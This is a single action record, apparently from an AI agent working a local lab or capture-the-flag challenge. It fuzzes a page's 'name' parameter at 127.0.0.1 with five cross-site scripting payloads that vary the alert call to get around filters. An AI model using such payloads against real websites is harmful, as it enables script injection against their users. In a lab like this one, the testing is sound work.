# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":5,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["window.alert(String.fromCharCode(88,83,83))","top.alert(String.fromCharCode(88,83,83))","this.alert(String.fromCharCode(88,83,83))","alert.call(this,String.fromCharCode(88,83,83))","window.top.alert(String.fromCharCode(88,83,83))"]}},"identifier":"xss_alert_ref_variants"}
```

